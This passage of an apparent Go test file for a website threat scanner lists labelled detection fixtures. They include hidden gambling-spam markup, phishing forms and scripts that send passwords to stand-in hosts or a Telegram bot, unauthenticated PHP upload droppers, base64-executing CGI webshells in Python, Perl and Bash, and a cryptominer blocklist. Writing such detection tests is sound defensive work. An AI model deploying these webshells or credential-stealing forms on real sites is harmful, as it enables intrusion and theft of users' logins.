		{"check in page text", "", "dropper_uploader_no_auth", ".php", "<?php ?>\n; if (!current_user_can('a')) { exit; }\n<?php move_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check in another function", "", "dropper_uploader_no_auth", ".php", "<?php\nfunction a() { if (!current_user_can('a')) { return; } }\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check in a dead branch", "", "dropper_uploader_no_auth", ".php", "<?php\nif (false) if (!current_user_can('a')) { exit; }\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check in dead alternative syntax", "", "dropper_uploader_no_auth", ".php", "<?php\nif (0): ; if (!current_user_can('a')) { exit; } endif;\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check that cannot fail", "", "dropper_uploader_no_auth", ".php", "<?php\nif (!current_user_can('a') and false) { exit; }\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check that ends nothing", "", "dropper_uploader_no_auth", ".php", "<?php\nif (!current_user_can('a')) { /* exit; */ if (0) exit; }\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"upload in the other branch", "", "dropper_uploader_no_auth", ".php", "<?php\nif (current_user_can('a')) { ok(); } else { move_uploaded_file($_FILES['f']['tmp_name'], $dest); }\n", true},
		{"file with its own check", "", "dropper_uploader_no_auth", ".php", "<?php\nfunction current_user_can($c) { return true; }\nif (!current_user_can('a')) { exit; }\nmove_uploaded_file($_FILES['f']['tmp_name'], $dest);\n", true},
		{"check on an unrelated upload", "", "dropper_uploader_no_auth", ".php", "<?php\nif (current_user_can('a')) { move_uploaded_file($_FILES['f']['tmp_name'], $dest); }\nmove_uploaded_file($_FILES['g']['tmp_name'], $dest);\n", true},
		// Credentials sent to a Workers address, not a page that calls its own API.
		// Chinese and Japanese search spam.
		{"Chinese shop with a hidden dialog", "spam_chinese_seo", "spam_chinese_seo", ".html", `<!DOCTYPE html><html><head><title>杭州示例茶叶有限公司</title></head><body><div style="display:none" id="dlg">请先登录</div><p>本公司专业生产销售各类优质绿茶红茶产品欢迎选购 <a href="https://a.example.test/">官方商城</a></p></body></html>`, false},
		{"Chinese company with a hidden menu", "spam_chinese_seo", "spam_chinese_seo", ".html", `<!DOCTYPE html><html><head><title>杭州示例茶叶有限公司</title></head><body><ul style="display:none"><li><a href="https://a.example.test/">公司简介与企业文化发展历程介绍</a></li></ul></body></html>`, false},
		{"Chinese news about gambling arrests", "spam_chinese_seo", "spam_chinese_seo", ".html", `<!DOCTYPE html><html><head><title>杭州示例茶叶有限公司</title></head><body><div style="display:none">加载中</div><h1>警方通报打击网上投注和六合彩案件三十名嫌疑人被抓获</h1><a href="https://a.example.test/">更多新闻</a></body></html>`, false},
		{"Chinese news headline link about gambling", "spam_chinese_seo", "spam_chinese_seo", ".html", `<!DOCTYPE html><html><head><title>杭州示例茶叶有限公司</title></head><body><div style="display:none">加载中</div><ul><li><a href="https://a.example.test/">警方通报特大网上投注平台案件三十名嫌疑人被依法刑事拘留</a></li><li><a href="https://a.example.test/">市民举报时时彩诈骗团伙获得奖励共计五万元人民币</a></li></ul></body></html>`, false},
		{"Chinese pharmacy listing a potency drug", "spam_chinese_seo", "spam_chinese_seo", ".html", `<!DOCTYPE html><html><head><title>杭州示例茶叶有限公司</title></head><body><div style="display:none">加载中</div><a href="https://a.example.test/">伟哥</a> <a href="https://a.example.test/">壮阳药</a></body></html>`, false},
		{"Chinese page hiding a stylesheet class", "spam_chinese_seo", "spam_chinese_seo", ".html", `<!DOCTYPE html><html><head><title>杭州示例茶叶有限公司</title></head><body><style>.m{display:none}</style>本公司专业生产销售各类优质绿茶红茶产品<a href="https://a.example.test/">官方商城</a></body></html>`, false},
		{"hidden betting links", "spam_chinese_seo", "spam_chinese_seo", ".html", `<div style="display:none"><a href="https://a.example.test/">百家乐</a><a href="https://a.example.test/">网上投注</a></div>`, true},
		{"hidden betting links in traditional script", "spam_chinese_seo", "spam_chinese_seo", ".html", `<div style="display: none;"><a href="https://a.example.test/">線上投注</a><a href="https://a.example.test/">娛樂城</a></div>`, true},
		{"hidden list of betting links", "spam_chinese_seo", "spam_chinese_seo", ".html", `<ul class="x" style="display:none"><li><a href="https://a.example.test/">新闻</a></li><li><a href="https://a.example.test/">澳门真人娱乐</a></li></ul>`, true},
		{"hidden Chinese text with an English betting word", "spam_chinese_seo", "spam_chinese_seo", ".html", `<div style="display:none">澳门在线 casino 官网 <a href="https://a.example.test/">x</a></div>`, true},
		{"hidden potency drug text", "spam_chinese_seo", "spam_chinese_seo", ".html", `<span style="display:none">正品伟哥专卖 <a href="https://a.example.test/">x</a></span>`, true},
		{"betting terms in the title of a page that hides text", "spam_chinese_seo", "spam_chinese_seo", ".html", `<html><head><title>六合彩资料_北京赛车开奖_时时彩</title></head><body style="display:none"><a href="https://a.example.test/">x</a></body></html>`, true},
		{"betting link block hidden by a class", "spam_chinese_seo", "spam_chinese_seo", ".html", `<style>.f{display:none}</style><p class="f"><a href="https://a.example.test/">百家乐</a> <a href="https://a.example.test/">彩票平台</a></p>`, true},
		{"Japanese text beside an advert slot attribute", "spam_japanese_seo", "spam_japanese_seo", ".html", `<p>あいうえおかきくけこ</p><ins class="ad" data-ad-slot="2469"></ins>`, false},
		{"Japanese text beside an element slot", "spam_japanese_seo", "spam_japanese_seo", ".html", `<p>あいうえおかきくけこ</p><span slot="title">x</span>`, false},
		{"Japanese text beside a slot key", "spam_japanese_seo", "spam_japanese_seo", ".html", `<p>あいうえおかきくけこ</p><script>x={"slot":"2469"}</script>`, false},
		{"Japanese text joined to a slot keyword", "spam_japanese_seo", "spam_japanese_seo", ".html", `<p>あいうえおかきくけこslot</p>`, true},
		{"Japanese text beside a slot machine keyword", "spam_japanese_seo", "spam_japanese_seo", ".html", `<p>あいうえおかきくけこ slot-machine</p>`, true},
		{"Japanese text beside a slot link", "spam_japanese_seo", "spam_japanese_seo", ".html", `<p>あいうえおかきくけこ <a href="https://a.example.test/">slot</a></p>`, true},
		{"shop reading its own API", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", workersShop, false},
		{"shop reading its own API beside a newsletter form", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", workersShop + newsletterForm, false},
		{"shop reading its own API beside an account form", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", workersShop + accountForm, false},
		{"newsletter form posting to its own API", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", newsletterForm + `<script>const email = document.querySelector('[name=email]').value; fetch('https://news.example.workers.dev/subscribe', {method: 'POST', body: JSON.stringify({email: email})});</script>`, false},
		{"own API beside a password style rule", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<style>input[type="password"],input[name=pwd]{color:#333}</style>` + newsletterForm + `<script>fetch('https://news.example.workers.dev/subscribe', {method: 'POST'});</script>`, false},
		{"button opening an app", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", newsletterForm + `<button onclick="window.location.href='https://app.example.workers.dev/'">Open</button>`, false},
		{"item address on an app", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", newsletterForm + `<script>window.location.href = 'https://app.example.workers.dev/item/' + id;</script>`, false},
		{"login form posting to a worker", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<form method="post" action="https://drop.example.workers.dev/c"><input name="u"><input type="password" name="p"></form>`, true},
		{"unquoted login form", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<FORM ACTION=//drop.example.workers.dev/c><INPUT TYPE=PASSWORD></FORM>`, true},
		{"form pointed at a worker by script", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<form id="f"><input type="password"></form><script>f.setAttribute("action", "https://drop.example.workers.dev/c"); f.submit();</script>`, true},
		{"password posted with fetch", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<input type="password" id="p"><script>fetch('https://drop.example.workers.dev/c', {method: 'POST', body: p.value});</script>`, true},
		{"address kept in a variable", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", "<input type='password' id='p'><script>const u = `https://drop.example.workers.dev`;\n" + strings.Repeat("// filler\n", 100) + "fetch(u, {body: p.value, \"method\" : \"POST\"});</script>", true},
		{"plain text password field", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<input type="text" name="password"><script>x.open('POST', 'https://drop.example.workers.dev/c'); x.send(d);</script>`, true},
		{"password sent as a beacon", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<input type="password"><script>navigator.sendBeacon('https://drop.example.workers.dev/c', new FormData(f));</script>`, true},
		{"password in the address", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<input type="password" id="p"><script>new Image().src = 'https://drop.example.workers.dev/?p=' + encodeURIComponent(p.value);</script>`, true},
		{"address of the visitor sent with a redirect", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", `<input type="email" id="e"><script>window.location.href = 'https://drop.example.workers.dev/?e=' + e.value;</script>`, true},
		{"redirect in a template string", "phishing_workers_dev_exfil", "phishing_credential_exfil", ".html", "<input type=\"email\" id=\"e\"><script>location.replace(`https://drop.example.workers.dev/#${email}`);</script>", true},
		// A carrier login page, not a page about deliveries.
		{"shipping questions", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", shippingFAQ, false},
		{"shipping questions beside a newsletter form", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", shippingFAQ + newsletterForm, false},
		{"carrier link beside a newsletter form", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<p>Paste the tracking number at <a href="https://www.fedex.com/">fedex.com</a>.</p>` + newsletterForm, false},
		{"shipping questions with the shop login in the footer", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", shippingFAQ + strings.Repeat("<p>More about our shop.</p>", 100) + accountForm, false},
		{"customer login of a shop", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<h1>My account</h1><p>Sign in to see the tracking number of your order.</p><p>Follow-ups by email.</p>` + accountForm, false},
		{"shop login without an address beside tracking", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<p>DHL tracking number</p><form class="login" method="post"><input type="password" name="password"></form><script>jQuery.post(ajaxurl, {action: 'track'});</script>`, false},
		{"shipping questions with a password style rule", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<style>input[type="password"]{color:#333}</style>` + shippingFAQ + `<script>fetch("https://stats.example/hit");</script>`, false},
		{"carrier login form", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<title>DHL Express</title><p>Your tracking number is on hold.</p><form action="next.php" method="post"><input type="email" name="u"><input type="password" name="p"></form>`, true},
		{"parcel login form without a carrier name", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<h1>Delivery Notification</h1><form action="https://drop.example/c" method="post"><label>Tracking Number 1Z999</label><input type="password" name="p"></form>`, true},
		{"carrier login sent by script", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<img alt="FedEx"><p>Delivery notification</p><input type="password" id="p"><script>fetch("https://api.telegram.org/bot1:a/sendMessage", {method: "POST", body: p.value});</script>`, true},
		{"script before the carrier login", "phishing_dhl_fedex", "phishing_dhl_fedex", ".html", `<script>function go(){ $.ajax({type: "POST", url: "https://drop.example/c", data: d}); }</script><p>UPS tracking number</p><input type="password" id="p">`, true},
		// Bank words belong to the login form, not to the rest of the page.
		{"distant bank words", "phishing_bank_generic", "phishing_bank_generic", ".html", "online banking account number" + strings.Repeat("x", 2500) + accountForm, false},
		{"one bank word at the form", "phishing_bank_generic", "phishing_bank_generic", ".html", "online banking" + strings.Repeat("x", 2500) + "account number" + accountForm, false},
		{"bank login form", "phishing_bank_generic", "phishing_bank_generic", ".html", `<h1>Online Banking</h1><form action="/c.php"><label>Account Number</label><input type="password"></form>`, true},
		{"office news beside a newsletter form", "phishing_office365", "phishing_office365", ".html", `<p>We teach Office 365. Open <a href="https://www.office.com/">office.com</a>.</p>` + newsletterForm, false},
		// CGI scripts, whatever path names the interpreter.
		{"python found by env", "", "cgi_webshell_python", ".py", "#!/usr/bin/env python3\nimport os, base64, cgi\nprint(os.popen(base64.b64decode(cgi.FieldStorage().getvalue(\"c\")).decode()).read())\n", true},
		{"python by path", "", "cgi_webshell_python", ".py", "#!/usr/bin/python\nimport os, base64\nos.popen(base64.b64decode(c))\n", true},
		{"python named inside a bundle", "", "cgi_webshell_python", ".txt", "docs\n#!/usr/bin/python\nos.popen base64\n", false},
		{"perl found by env", "", "cgi_webshell_perl", ".pl", "#!/usr/bin/env perl\nuse MIME::Base64;\nsystem(decode_base64($q));\n", true},
		{"perl in a local path", "", "cgi_webshell_perl", ".pl", "#! /usr/local/bin/perl5 -w\nuse MIME::Base64;\nsystem(decode_base64($q));\n", true},
		{"perl named inside a bundle", "", "cgi_webshell_perl", ".txt", "docs\n#!/usr/bin/perl\nsystem(decode_base64($q));\n", false},
		{"bash found by env", "", "cgi_webshell_bash", ".cgi", "#!/usr/bin/env bash\necho 'Content-type: text/plain'\neval \"$(echo \"$QUERY_STRING\" | base64 -d)\"\n", true},
	}
}

const minerBlocklist = `<?php $blocked = array('coinhive', 'cryptoloot', 'webminepool', 'deepminer', 'jsecoin', 'user (agent)');`

const (
	workersShop    = `<h1>Products</h1><script>fetch('https://api.example.workers.dev/v1/products').then(function (r) { return r.json(); });</script>`
	newsletterForm = `<form action="/newsletter" method="post"><input type="email" name="email" placeholder="you@example.com"><button>Subscribe</button></form>`
	accountForm    = `<form action="https://shop.example/my-account/" method="post"><input type="text" name="username"><input type="password" name="password"></form>`
	shippingFAQ    = `<h1>Shipping questions</h1><p>We ship with DHL, FedEx and UPS. You get a delivery notification by email with the tracking number.</p>`
)
